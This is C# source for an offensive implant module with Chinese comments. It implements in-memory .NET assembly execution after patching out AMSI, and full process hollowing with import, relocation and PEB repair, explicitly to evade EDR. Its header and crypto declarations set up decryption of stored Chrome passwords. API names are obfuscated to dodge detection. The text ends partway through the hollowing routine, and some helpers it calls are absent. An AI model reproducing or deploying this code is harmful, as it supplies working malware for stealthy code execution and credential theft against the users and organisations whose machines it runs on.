// YjEvasionMemory.cs，对抗层第五批：内存执行 / 进程镂空 / 无文件 PowerShell / 浏览器密码
//
// 前四批把自保铺满了（反调试、反沙箱、ETW 静音、AMSI、凭据、注入、反取证），
// 本文件补三个结构性缺口：
//
//   ① 不能扩展。Python 轨靠 exec() 把能力包注入内存，C# 是静态编译产物，没有
//      解释器。memexec 用 Assembly.Load 反射加载内存里的 .NET 程序集把这条路
//      接上：小马只带核心功能（体积小、特征少），要用什么就内存里加载什么，
//      全程不落盘。
//
//   ② 注入手段不够硬。CreateRemoteThread 是 EDR 的头号检测点；APC 对 GUI 进程
//      不触发（GetMessage 非可警报等待）、Early Bird 阶段 loader lock 未释放
//      跑不了 DLL。hollow 走进程镂空：挂起创建 → 卸载映像 → 覆盖写入 → 改入口
//      点 → 恢复线程，能跑完整 PE，全程没有远程建线程这个动作。
//
//   ③ 战利品太薄。browser 命令只把 Login Data 复制出来，拿回来是一堆二进制。
//      browserpass 直接在本机解：DPAPI 取 AES key → AES-256-GCM 解每条密码 →
//      输出明文表格。SQLite 用自带的极简页解析器读，不依赖任何驱动。
//
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof、表达式体成员。

using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static partial class EvasionMemory
    {
        // ============================================================ 助手 ==
        static string D(string b64) { return Evasion.Dec(b64); }

        static string A(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static int I(Dictionary<string, object> a, string k, int dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToInt32(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        static bool B(Dictionary<string, object> a, string k, bool dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToBoolean(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        // ======================================================= P/Invoke ==
        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool CloseHandle(IntPtr h);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr VirtualAllocEx(IntPtr proc, IntPtr addr, UIntPtr size,
                                            uint allocType, uint protect);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr proc, IntPtr addr, byte[] buf,
                                              UIntPtr size, out UIntPtr written);

        [DllImport("kernel32", CharSet = CharSet.Ansi)]
        static extern IntPtr GetModuleHandleA(string name);

        [DllImport("kernel32", CharSet = CharSet.Ansi, SetLastError = true)]
        static extern IntPtr GetProcAddress(IntPtr mod, string name);

        // 按序号取函数地址的重载：GetProcAddress 的第二个参数是
        // MAKEINTRESOURCE(ordinal)，即把序号当指针传，所以这里声明成 IntPtr。
        [DllImport("kernel32", EntryPoint = "GetProcAddress", SetLastError = true)]
        static extern IntPtr GetProcAddressOrd(IntPtr mod, IntPtr ordinal);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcessW(string app, string cmd,
                                          IntPtr pa, IntPtr ta, bool inherit, uint flags,
                                          IntPtr env, string cwd,
                                          ref SI si, out PI pi);

        [DllImport("kernel32", SetLastError = true)]
        static extern uint ResumeThread(IntPtr h);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool GetThreadContext(IntPtr hThread, IntPtr ctx);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool SetThreadContext(IntPtr hThread, IntPtr ctx);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr VirtualAlloc(IntPtr addr, UIntPtr size, uint allocType, uint protect);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualFree(IntPtr addr, UIntPtr size, uint freeType);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualProtect(IntPtr addr, UIntPtr size, uint newProtect, out uint oldProtect);

        [DllImport("kernel32")]
        static extern IntPtr CreateThread(IntPtr sa, UIntPtr stack, IntPtr start,
                                          IntPtr param, uint flags, out uint tid);

        [DllImport("kernel32")]
        static extern uint WaitForSingleObject(IntPtr h, uint ms);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool GetExitCodeProcess(IntPtr h, out uint code);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool TerminateProcess(IntPtr h, uint code);

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct SI
        {
            public int cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public int dwX, dwY, dwXSize, dwYSize;
            public int dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PI
        {
            public IntPtr hProcess, hThread;
            public int dwProcessId, dwThreadId;
        }

        // ---- ntdll：动态取地址，避免 DllImport 里出现明文字符串 ----
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate int NtUnmapViewOfSectionFn(IntPtr proc, IntPtr baseAddr);

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        delegate int NtQueryInformationProcessFn(IntPtr proc, int cls, IntPtr info,
                                                 int len, out int retLen);

        // ---- crypt32：DPAPI 解 Chrome 的 AES key ----
        [StructLayout(LayoutKind.Sequential)]
        struct DATA_BLOB
        {
            public int cbData;
            public IntPtr pbData;
        }

        [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CryptUnprotectData(ref DATA_BLOB pDataIn, IntPtr ppszDataDescr,
                                              IntPtr pOptionalEntropy, IntPtr pvReserved,
                                              IntPtr pPromptStruct, int dwFlags,
                                              out DATA_BLOB pDataOut);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr LocalFree(IntPtr h);

        // ---- bcrypt：AES-256-GCM（.NET 4.x 没有 AesGcm 类，只能走 CNG）----
        [DllImport("bcrypt.dll", CharSet = CharSet.Unicode)]
        static extern int BCryptOpenAlgorithmProvider(out IntPtr phAlg, string pszAlgId,
                                                      string pszImplementation, int dwFlags);

        [DllImport("bcrypt.dll", CharSet = CharSet.Unicode)]
        static extern int BCryptSetProperty(IntPtr hObject, string pszProperty,
                                            byte[] pbInput, int cbInput, int dwFlags);

        [DllImport("bcrypt.dll")]
        static extern int BCryptGenerateSymmetricKey(IntPtr hAlg, out IntPtr phKey,
                                                     IntPtr pbKeyObject, int cbKeyObject,
                                                     byte[] pbSecret, int cbSecret, int dwFlags);

        [DllImport("bcrypt.dll")]
        static extern int BCryptDecrypt(IntPtr hKey, byte[] pbInput, int cbInput,
                                        IntPtr pPaddingInfo, byte[] pbIV, int cbIV,
                                        byte[] pbOutput, int cbOutput,
                                        out int pcbResult, int dwFlags);

        [DllImport("bcrypt.dll")]
        static extern int BCryptDestroyKey(IntPtr hKey);

        [DllImport("bcrypt.dll")]
        static extern int BCryptCloseAlgorithmProvider(IntPtr hAlg, int dwFlags);

        [StructLayout(LayoutKind.Sequential)]
        struct BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO
        {
            public int cbSize;
            public int dwInfoVersion;
            public IntPtr pbNonce;
            public int cbNonce;
            public IntPtr pbAuthData;
            public int cbAuthData;
            public IntPtr pbTag;
            public int cbTag;
            public IntPtr pbMacContext;
            public int cbMacContext;
            public int cbAAD;
            public long cbData;
            public int dwFlags;
        }

        // ==================================================== ① 内存执行 ==
        /// <summary>
        /// 把一段 .NET 程序集（exe/dll 的字节流）直接加载进当前进程并执行入口点。
        ///
        /// 这是 C# 轨的能力包机制，小马可以只带最小核心上线，后续需要什么功能就
        /// memexec 加载什么，全程不落盘、不留文件时间戳。
        ///
        /// 三个必须处理的细节：
        ///   1. .NET 4.8 把 AMSI 接进了 Assembly.Load，字节流会被扫，所以先调
        ///      PatchG() 摘掉本进程的 AmsiScanBuffer。
        ///   2. 加载进来的程序集若引用同目录其他 dll，CLR 会去探测原始位置，挂
        ///      AssemblyResolve 从当前目录/自身目录补解析。
        ///   3. 入口点输出默认写到 Console，winexe 下没有控制台，输出会丢。临时
        ///      把 Console.Out 重定向到 StringWriter，执行完再还原。
        /// </summary>
        public static string M1(string b64, string args, bool run)
        {
            var sb = new StringBuilder();
            byte[] raw;
            try { raw = Convert.FromBase64String((b64 ?? "").Trim()); }
            catch (Exception ex) { return "[FAIL] base64 解码失败：" + ex.Message + "\n"; }
            if (raw.Length < 2) return "[FAIL] 载荷为空\n";
            if (raw[0] != 0x4D || raw[1] != 0x5A)
                return "[FAIL] 不是 PE 文件（缺 MZ 头），memexec 只接受 .NET 程序集\n";

            // ① 摘 AMSI，否则 Assembly.Load 的字节流会被扫出特征
            string amsi = Evasion.PatchG();
            sb.Append("[AMSI] ").Append(amsi.Replace("\n", " ").Trim()).Append("\n");

            // ② 依赖解析：先自身目录，再当前工作目录
            ResolveEventHandler h = null;
            h = delegate (object s, ResolveEventArgs e)
            {
                try
                {
                    string want = new AssemblyName(e.Name).Name + ".dll";
                    string selfDir = "";
                    try
                    {
                        string me = Executor.Self();
                        if (me.Length == 0) me = Util.SelfPath();
                        selfDir = Path.GetDirectoryName(me);
                    }
                    catch (Exception) { }
                    string[] dirs = new string[] { selfDir, Environment.CurrentDirectory };
                    foreach (string d in dirs)
                    {
                        if (d == null || d.Length == 0) continue;
                        string p = Path.Combine(d, want);
                        if (File.Exists(p)) return Assembly.LoadFrom(p);
                    }
                }
                catch (Exception) { }
                return null;
            };
            AppDomain.CurrentDomain.AssemblyResolve += h;

            Assembly asm;
            try { asm = Assembly.Load(raw); }
            catch (Exception ex)
            {
                AppDomain.CurrentDomain.AssemblyResolve -= h;
                return sb.Append("[FAIL] Assembly.Load：").Append(ex.GetType().Name)
                         .Append(": ").Append(ex.Message).Append("\n").ToString();
            }

            MethodInfo ep = asm.EntryPoint;
            sb.Append("[OK]   已加载 ").Append(asm.GetName().Name)
              .Append("  (").Append(raw.Length).Append(" B)\n");

            if (ep == null)
            {
                // 没有入口点（典型是纯 DLL）→ 列出可调用的公开静态方法
                sb.Append("[--]   该程序集无入口点，可用类型与方法：\n");
                int n = 0;
                try
                {
                    foreach (Type t in asm.GetTypes())
                    {
                        if (!t.IsPublic) continue;
                        foreach (MethodInfo m in t.GetMethods(BindingFlags.Public | BindingFlags.Static))
                        {
                            if (m.DeclaringType != t) continue;
                            sb.Append("         ").Append(t.FullName).Append('.')
                              .Append(m.Name).Append("(");
                            ParameterInfo[] ps = m.GetParameters();
                            for (int i = 0; i < ps.Length; i++)
                            {
                                if (i > 0) sb.Append(", ");
                                sb.Append(ps[i].ParameterType.Name);
                            }
                            sb.Append(")\n");
                            if (++n >= 40) break;
                        }
                        if (n >= 40) break;
                    }
                }
                catch (Exception) { }
                if (n == 0) sb.Append("         （无公开静态方法）\n");
                AppDomain.CurrentDomain.AssemblyResolve -= h;
                return sb.ToString();
            }

            if (!run)
            {
                sb.Append("[--]   入口点：").Append(ep.DeclaringType.FullName).Append('.')
                  .Append(ep.Name).Append("（未执行，加 run=true 才真正跑）\n");
                AppDomain.CurrentDomain.AssemblyResolve -= h;
                return sb.ToString();
            }

            // ③ 重定向 Console 输出
            ParameterInfo[] eps = ep.GetParameters();
            object[] pv = null;
            if (eps.Length == 1 && eps[0].ParameterType == typeof(string[]))
                pv = new object[] { (args ?? "").Length == 0 ? new string[0] : args.Split(' ') };
            else if (eps.Length > 0)
                pv = new object[eps.Length];

            var sw = new StringWriter();
            TextWriter oldOut = null, oldErr = null;
            bool redirected = false;
            object ret = null;
            string err = null;
            try
            {
                try
                {
                    oldOut = Console.Out;
                    oldErr = Console.Error;
                    Console.SetOut(sw);
                    Console.SetError(sw);
                    redirected = true;
                }
                catch (Exception) { }

                ret = ep.Invoke(null, pv);
            }
            catch (TargetInvocationException tie)
            {
                err = tie.InnerException != null
                    ? tie.InnerException.GetType().Name + ": " + tie.InnerException.Message
                    : tie.Message;
            }
            catch (Exception ex) { err = ex.GetType().Name + ": " + ex.Message; }
            finally
            {
                if (redirected)
                {
                    try { Console.SetOut(oldOut); Console.SetError(oldErr); } catch (Exception) { }
                }
                AppDomain.CurrentDomain.AssemblyResolve -= h;
            }

            string captured = "";
            try { captured = sw.ToString(); } catch (Exception) { }
            if (captured.Length > 0) sb.Append(captured).Append("\n");
            if (err != null) sb.Append("[FAIL] 入口点异常：").Append(err).Append("\n");
            else if (ret != null) sb.Append("[OK]   返回值：").Append(ret.ToString()).Append("\n");
            else sb.Append("[OK]   入口点执行完毕\n");
            return sb.ToString();
        }

        // ==================================================== ② 进程镂空 ==
        /// <summary>
        /// Process Hollowing：把一个完整 PE 塞进另一个进程的地址空间并让它跑起来。
        ///
        /// 和 inject / apc 的区别：
        ///   inject  → CreateRemoteThread，EDR 必查
        ///   apc     → 排队 APC，GUI 进程不触发；Early Bird 跑不了 DLL
        ///   hollow  → 挂起创建进程 → 卸掉它的原始映像 → 覆盖成我们的 PE →
        ///             改主线程入口点 → 恢复。全程没有远程建线程。
        ///
        /// 步骤，每一步都可失败、全部带错误码：
        ///   1. CreateProcessW(CREATE_SUSPENDED) 起宿主
        ///   2. NtQueryInformationProcess 拿 PEB → 读 ImageBaseAddress
        ///   3. NtUnmapViewOfSection 卸掉宿主原映像
        ///   4. VirtualAllocEx 在原基址分配（大小 = SizeOfImage）
        ///   5. 写 PE 头 + 逐节写入
        ///   6. 读线程 CONTEXT，把 Rcx 改成新入口点（x64 首个参数走 Rcx）
        ///   7. ResumeThread
        /// </summary>
        public static string M2(string peB64, string hostExe, string cmdArgs)
        {
            return M2(peB64, hostExe, cmdArgs, 4000);
        }

        public static string M2(string peB64, string hostExe, string cmdArgs, int waitMs)
        {
            var sb = new StringBuilder();
            byte[] pe;
            try { pe = Convert.FromBase64String((peB64 ?? "").Trim()); }
            catch (Exception ex) { return "[FAIL] base64 解码失败：" + ex.Message + "\n"; }
            if (pe.Length < 0x200) return "[FAIL] PE 太小，不像是有效映像\n";
            if (pe[0] != 0x4D || pe[1] != 0x5A) return "[FAIL] 缺 MZ 头\n";

            string host = (hostExe ?? "").Trim();
            if (host.Length == 0) host = HostExe();
            if (host.Length == 0 || !File.Exists(host))
                return "[FAIL] 宿主不存在：" + host + "\n";

            // ---- 解析 PE 结构 ----
            int peOff;
            try { peOff = BitConverter.ToInt32(pe, 0x3C); }
            catch (Exception) { return "[FAIL] 读 e_lfanew 越界\n"; }
            if (peOff <= 0 || peOff + 0x100 > pe.Length) return "[FAIL] e_lfanew 非法\n";
            if (pe[peOff] != 0x50 || pe[peOff + 1] != 0x45)
                return "[FAIL] 缺 PE 签名\n";

            int fh = peOff + 4;                       // FileHeader
            int nSec = BitConverter.ToUInt16(pe, fh + 2);
            int optSize = BitConverter.ToUInt16(pe, fh + 16);
            int opt = fh + 20;                        // OptionalHeader
            int magic = BitConverter.ToUInt16(pe, opt);
            if (magic != 0x20B)
                return "[FAIL] 不是 PE32+（当前植入体是 x64，只能镂空 64 位映像）\n";

            long imageBase = BitConverter.ToInt64(pe, opt + 0x18);
            int sizeOfImage = BitConverter.ToInt32(pe, opt + 0x38);
            int sizeOfHeaders = BitConverter.ToInt32(pe, opt + 0x3C);
            int entryRva = BitConverter.ToInt32(pe, opt + 0x10);
            if (sizeOfImage <= 0 || sizeOfHeaders <= 0)
                return "[FAIL] SizeOfImage/SizeOfHeaders 非法\n";

            // ---- .NET 托管程序集检测 ----
            // DataDirectory[14] = CLR Runtime Header。非 0 说明这是托管程序集。
            // 托管程序集的入口点是一段 IL stub，必须有 CLR 才能跑；宿主进程
            // （svchost/notepad）里没有 CLR，镂空进去必然崩。这类映像该走 memexec。
            int ddOff = opt + 0x70;
            int clrRva = 0;
            if (ddOff + 15 * 8 <= pe.Length)
                clrRva = BitConverter.ToInt32(pe, ddOff + 14 * 8);
            if (clrRva != 0)
                return "[FAIL] 这是 .NET 托管程序集（CLR 头 RVA=0x" + clrRva.ToString("X") + "）\n" +
                       "       宿主进程没有 CLR，镂空进去无法执行。\n" +
                       "       托管程序集请改用 memexec（在本进程已有的 CLR 里加载）。\n" +
                       "       hollow 只适用于原生 PE（C/C++ 编译的无托管映像）。\n";

            sb.Append("===== 进程镂空 =====\n");
            sb.Append("宿主     : ").Append(host).Append("\n");
            sb.Append("映像     : ").Append(pe.Length).Append(" B, ImageBase=0x")
              .Append(imageBase.ToString("X")).Append(", SizeOfImage=0x")
              .Append(sizeOfImage.ToString("X")).Append("\n");
            sb.Append("入口 RVA : 0x").Append(entryRva.ToString("X")).Append("\n");
            sb.Append("节数     : ").Append(nSec).Append("\n");

            // ---- ① 挂起创建 ----
            var si = new SI();
            si.cb = Marshal.SizeOf(typeof(SI));
            si.dwFlags = 0x00000001;
            si.wShowWindow = 0;
            PI pi;
            // 命令行必须带上参数：绝大多数原生映像（cmd / ping / 各类服务程序）
            // 都从 GetCommandLineW 取自己的参数，只给路径等于让它们裸跑。
            string cmdline = "\"" + host + "\"";
            if (!string.IsNullOrEmpty(cmdArgs)) cmdline += " " + cmdArgs;
            sb.Append("命令行   : ").Append(cmdline).Append("\n");
            // CREATE_SUSPENDED(0x4) | CREATE_NO_WINDOW(0x08000000)
            bool ok = CreateProcessW(host, cmdline,
                                     IntPtr.Zero, IntPtr.Zero, false,
                                     0x00000004 | 0x08000000,
                                     IntPtr.Zero, null, ref si, out pi);
            if (!ok)
                return sb.Append("[FAIL] CreateProcessW 失败 (err ")
                         .Append(Marshal.GetLastWin32Error()).Append(")\n").ToString();
            sb.Append("[OK]   挂起创建 pid=").Append(pi.dwProcessId).Append("\n");

            try
            {
                // ---- ② 读 PEB → ImageBaseAddress ----
                IntPtr ntdll = GetModuleHandleA(D(YjStringsMemory.K10));
                if (ntdll == IntPtr.Zero)
                {
                    sb.Append("[FAIL] 取不到 ntdll 基址\n");
                    return sb.ToString();
                }
                IntPtr pQip = GetProcAddress(ntdll, D(YjStringsMemory.K12));
                IntPtr pUnmap = GetProcAddress(ntdll, D(YjStringsMemory.K11));
                if (pQip == IntPtr.Zero || pUnmap == IntPtr.Zero)
                {
                    sb.Append("[FAIL] 取不到 NtQueryInformationProcess / NtUnmapViewOfSection\n");
                    return sb.ToString();
                }
                NtQueryInformationProcessFn Qip =
                    (NtQueryInformationProcessFn)Marshal.GetDelegateForFunctionPointer(
                        pQip, typeof(NtQueryInformationProcessFn));
                NtUnmapViewOfSectionFn Unmap =
                    (NtUnmapViewOfSectionFn)Marshal.GetDelegateForFunctionPointer(
                        pUnmap, typeof(NtUnmapViewOfSectionFn));

                // PROCESS_BASIC_INFORMATION（x64）：
                //   +0x00 ExitStatus / +0x08 PebBaseAddress / +0x10 AffinityMask
                IntPtr pbi = Marshal.AllocHGlobal(48);
                int retLen;
                int st = Qip(pi.hProcess, 0, pbi, 48, out retLen);
                if (st != 0)
                {
                    Marshal.FreeHGlobal(pbi);
                    sb.Append("[FAIL] NtQueryInformationProcess 返回 0x")
                      .Append(st.ToString("X")).Append("\n");
                    return sb.ToString();
                }
                IntPtr peb = Marshal.ReadIntPtr(pbi, 8);
                Marshal.FreeHGlobal(pbi);
                if (peb == IntPtr.Zero)
                {
                    sb.Append("[FAIL] PebBaseAddress 为空\n");
                    return sb.ToString();
                }

                // 读目标进程 PEB+0x10 的 ImageBaseAddress
                byte[] ibBuf = new byte[8];
                UIntPtr got;
                if (!ReadProcessMemory(pi.hProcess, (IntPtr)(peb.ToInt64() + 0x10),
                                       ibBuf, (UIntPtr)8, out got))
                {
                    sb.Append("[FAIL] 读 PEB.ImageBaseAddress 失败 (err ")
                      .Append(Marshal.GetLastWin32Error()).Append(")\n");
                    return sb.ToString();
                }
                long oldBase = BitConverter.ToInt64(ibBuf, 0);
                sb.Append("[--]   宿主原 ImageBase=0x").Append(oldBase.ToString("X")).Append("\n");

                // ---- ③ 卸掉原映像 ----
                int ur = Unmap(pi.hProcess, (IntPtr)oldBase);
                sb.Append(ur == 0 ? "[OK]   已卸载宿主原映像\n"
                                  : ("[WARN] NtUnmapViewOfSection 返回 0x" + ur.ToString("X") +
                                     "（映像可能本就未加载，继续）\n"));

                // ---- ④ 在目标基址分配 ----
                // MEM_COMMIT|MEM_RESERVE = 0x3000, PAGE_EXECUTE_READWRITE = 0x40
                IntPtr mem = VirtualAllocEx(pi.hProcess, (IntPtr)imageBase,
                                            (UIntPtr)(uint)sizeOfImage, 0x3000, 0x40);
                bool relocated = false;
                if (mem == IntPtr.Zero)
                {
                    // 目标基址被占（ASLR 已把它分给别的模块）→ 退到任意地址。
                    // 此时映像里的绝对地址全是按 imageBase 算的，必须修重定位表，
                    // 否则只要代码碰到任何一个绝对地址就崩。
                    mem = VirtualAllocEx(pi.hProcess, IntPtr.Zero,
                                         (UIntPtr)(uint)sizeOfImage, 0x3000, 0x40);
                    if (mem == IntPtr.Zero)
                    {
                        sb.Append("[FAIL] VirtualAllocEx 失败 (err ")
                          .Append(Marshal.GetLastWin32Error()).Append(")\n");
                        return sb.ToString();
                    }
                    relocated = true;
                    sb.Append("[WARN] 原基址 0x").Append(imageBase.ToString("X"))
                      .Append(" 被占，改分配到 0x").Append(mem.ToInt64().ToString("X"))
                      .Append("\n");
                }
                else
                {
                    sb.Append("[OK]   已分配 0x").Append(mem.ToInt64().ToString("X")).Append("\n");
                }

                // ---- ⑤ 写 PE 头 + 各节 ----
                byte[] hdr = new byte[sizeOfHeaders];
                Buffer.BlockCopy(pe, 0, hdr, 0, Math.Min(sizeOfHeaders, pe.Length));
                if (!WriteProcessMemory(pi.hProcess, mem, hdr, (UIntPtr)(uint)hdr.Length, out got))
                {
                    sb.Append("[FAIL] 写 PE 头失败 (err ")
                      .Append(Marshal.GetLastWin32Error()).Append(")\n");
                    return sb.ToString();
                }

                int secOff = opt + optSize;
                int wrote = 0;
                for (int i = 0; i < nSec; i++)
                {
                    int s = secOff + i * 40;
                    if (s + 40 > pe.Length) break;
                    int vsize = BitConverter.ToInt32(pe, s + 8);
                    int vaddr = BitConverter.ToInt32(pe, s + 12);
                    int rawSize = BitConverter.ToInt32(pe, s + 16);
                    int rawPtr = BitConverter.ToInt32(pe, s + 20);
                    if (rawSize <= 0 || rawPtr <= 0 || rawPtr + rawSize > pe.Length) continue;
                    byte[] body = new byte[rawSize];
                    Buffer.BlockCopy(pe, rawPtr, body, 0, rawSize);

                    // 重定位：这段节可能落在 .reloc 里。如果映像被挪了位置，
                    // 先把这张表里记录的每个地址按 (newBase - oldBase) 的差值修正，
                    // 再写进目标进程，否则写进去的仍是按旧基址算的绝对地址。
                    if (relocated)
                        ApplyRelocs(body, vaddr, rawSize, pe, opt, ddOff,
                                    mem.ToInt64() - imageBase);

                    if (!WriteProcessMemory(pi.hProcess,
                                            (IntPtr)(mem.ToInt64() + vaddr),
                                            body, (UIntPtr)(uint)body.Length, out got))
                    {
                        sb.Append("[WARN] 节 ").Append(i).Append(" 写入失败 (err ")
                          .Append(Marshal.GetLastWin32Error()).Append(")\n");
                        continue;
                    }
                    wrote++;
                    if (vsize > 0 && rawSize > vsize) { /* 多余部分无害 */ }
                }
                sb.Append("[OK]   已写入 ").Append(wrote).Append(" / ").Append(nSec).Append(" 个节\n");

                // ---- ⑤b 修复导入表（IAT）----
                // 漏了这一步必然秒退。宿主进程的加载器在 CreateProcess 时就已经
                // 跑完，它解析的是宿主自己的导入表。把映像换成自己的之后，新映像
                // 的 IAT 里还是「DLL 名 + 函数名」的原始描述，不是真实函数地址，
                // 入口点第一次调 API 就跳到垃圾地址。
                //
                // 解法：在本进程里 GetModuleHandle/受限 LoadLibrary + GetProcAddress
                // 拿到真实地址，再写进目标进程的 IAT。系统 DLL 是 KnownDLL，在所有
                // 进程里基址相同，所以本进程算出的地址在目标进程同样有效。
                //
                // 放在独立线程里跑并限时，LoadLibrary 一旦阻塞（某些现代 UI DLL
                // 会在非 GUI 进程里卡在 dispatcher 初始化），不能拖死整个会话。
                int fixN = -1;
                {
                    Thread th = new Thread(delegate ()
                    {
                        try { fixN = FixImports(pe, pi.hProcess, mem, opt, ddOff, sb); }
                        catch (Exception) { fixN = -2; }
                    });
                    th.IsBackground = true;
                    th.Start();
                    if (!th.Join(8000))
                    {
                        sb.Append("[WARN] IAT 修复超时（>8s），放弃剩余导入。\n");
                        sb.Append("       映像可能因缺导入而崩溃，但不影响植入体本身。\n");
                        fixN = -3;
                    }
                }
                if (fixN >= 0)
                    sb.Append("[OK]   已修复 ").Append(fixN).Append(" 个导入函数\n");

                // ---- ⑤c 修 PEB / LDR ----
                // 不做这一步，镂空看起来成功但目标进程必然 0xC0000005：
                //   · PEB+0x10 ImageBaseAddress 还指着被卸载的宿主映像；
                //   · PEB+0x18 的 PEB_LDR_DATA 里，InLoadOrderModuleList 仍然挂着
                //     宿主模块的 LDR_DATA_TABLE_ENTRY，其 DllBase 指向已释放内存。
                // 入口代码哪怕只有 `mov eax,42; ret`，线程返回后也会走
                // RtlUserThreadStart → LdrShutdownThread，遍历这张模块链表，一碰
                // DllBase 就是访问违例。所以两处必须一起改。
                //
                // x64 偏移：
                //   PEB            : +0x10 ImageBaseAddress  +0x18 Ldr
                //   PEB_LDR_DATA   : +0x10 InLoadOrderModuleList
                //   LDR_DATA_TABLE : +0x00 InLoadOrderLinks  +0x30 DllBase
                //                    +0x38 EntryPoint        +0x40 SizeOfImage
                string pebFix = PatchLdr(pi.hProcess, peb, oldBase, mem.ToInt64(),
                                         entryRva, sizeOfImage);
                sb.Append(pebFix);

                // ---- ⑥ 改主线程入口点 ----
                // x64 CONTEXT 布局（固定 1232 字节）：
                //   +0x30 ContextFlags(4)  +0x78 Rax  +0x80 Rcx  +0x98 Rsp
                // 用 byte[] 操作，省掉定义上百个字段的 CONTEXT 结构。
                const int CTX_SIZE = 1232;
                const int CONTEXT_AMD64_FULL = 0x0010000B;
                IntPtr pctx = Marshal.AllocHGlobal(CTX_SIZE);
                bool ctxOk = false;
                try
                {
                    // 清零
                    for (int i = 0; i < CTX_SIZE; i++) Marshal.WriteByte(pctx, i, 0);
                    Marshal.WriteInt32(pctx, 0x30, CONTEXT_AMD64_FULL);
                    if (!GetThreadContext(pi.hThread, pctx))
                    {
                        sb.Append("[FAIL] GetThreadContext 失败 (err ")
                          .Append(Marshal.GetLastWin32Error()).Append(")\n");
                        return sb.ToString();
                    }
                    long newEntry = mem.ToInt64() + entryRva;
                    Marshal.WriteInt64(pctx, 0x80, newEntry);   // Rcx = 入口地址
                    if (!SetThreadContext(pi.hThread, pctx))
                    {
                        sb.Append("[FAIL] SetThreadContext 失败 (err ")
                          .Append(Marshal.GetLastWin32Error()).Append(")\n");
                        return sb.ToString();
                    }
                    ctxOk = true;
                    sb.Append("[OK]   Rcx → 0x").Append(newEntry.ToString("X")).Append("\n");
                }
                finally { Marshal.FreeHGlobal(pctx); }

                // ---- ⑦ 恢复线程 ----
                if (!ctxOk) return sb.ToString();

                // 有解不出来的序号导入时直接放弃。让它跑下去只会得到 0xC0000138
                // （STATUS_ORDINAL_NOT_FOUND），运维看到的是一句「进程崩了」，查不出
                // 原因。在恢复线程前终止并报出是哪个 DLL 的哪个序号，才是可操作的
                // 反馈。
                //
                // 典型成因：notepad 用 manifest 激活 comctl32 v6，导入 #345；镂空后
                // 的宿主是 svchost，激活上下文用的是 svchost 的 manifest，拿到的是
                // v5，v5 里没有 #345。这是镂空的固有边界：目标映像依赖自身 manifest
                // 或自身目录下的私有 DLL 时，换宿主就凑不齐运行环境，只能用 memexec
                // 或独立进程跑。
                if (s_ordMiss > 0)
                {
                    TerminateProcess(pi.hProcess, 0);
                    sb.Append("\n[FAIL] 有 ").Append(s_ordMiss)
                      .Append(" 个序号导入在本机解不出来，已终止目标（未恢复线程）。\n");
                    sb.Append("       跑下去只会得到 0xC0000138，不如现在停。\n");
                    sb.Append("       这类映像依赖宿主自身的 manifest / 私有 DLL，\n");
                    sb.Append("       换宿主凑不齐环境，请改用 memexec 或独立进程执行。\n");
                    return sb.ToString();
                }

                uint prev = ResumeThread(pi.hThread);
                sb.Append("[OK]   ResumeThread 返回 ").Append(prev)
                  .Append("（0xFFFFFFFF 表示失败）\n");

                // ---- ⑧ 等目标退出并回报退出码 ----
                // 退出码是镂空是否真正成功的唯一硬证据：
                //   ExitProcess(42) 的映像 → 42 说明节写入 + IAT 修复 + 入口跳转全对；
                //   0xC0000005 → 映像里的绝对地址/导入没修好；
                //   0xC0000142 → 依赖 DLL 没加载。
                // 不等待时进程秒退，运维只能看到「进程不见了」，无从判断。
                uint wms = (uint)(waitMs > 0 ? waitMs : 4000);
                uint wr = WaitForSingleObject(pi.hProcess, wms);
                if (wr == 0x00000102)   // WAIT_TIMEOUT
                {
                    sb.Append("[OK]   pid=").Append(pi.dwProcessId)
                      .Append(" 已存活 >").Append(wms).Append("ms，镂空成功（未退出）\n");
                }
                else if (wr == 0)
                {
                    uint ec;
                    if (GetExitCodeProcess(pi.hProcess, out ec))
                        sb.Append("[--]   目标退出码 = ").Append(ec)
                          .Append(" (0x").Append(ec.ToString("X8")).Append(")")
                          .Append(ec == 0 ? "  正常退出\n"
                                : (ec == 42 ? "  ★ 验证通过：节写入+IAT修复+入口跳转全部正确\n"
                                            : "  非 0，见下方提示\n")).ToString();
                }
                sb.Append("\npid=").Append(pi.dwProcessId)
                  .Append(" 宿主名在任务管理器里可见，但跑的是我们的映像。\n");
                sb.Append("若退出码 0xC0000005 → 重定位或导入未修复；\n");
                sb.Append("若退出码 0xC0000142 → 依赖 DLL 加载失败。\n");
            }
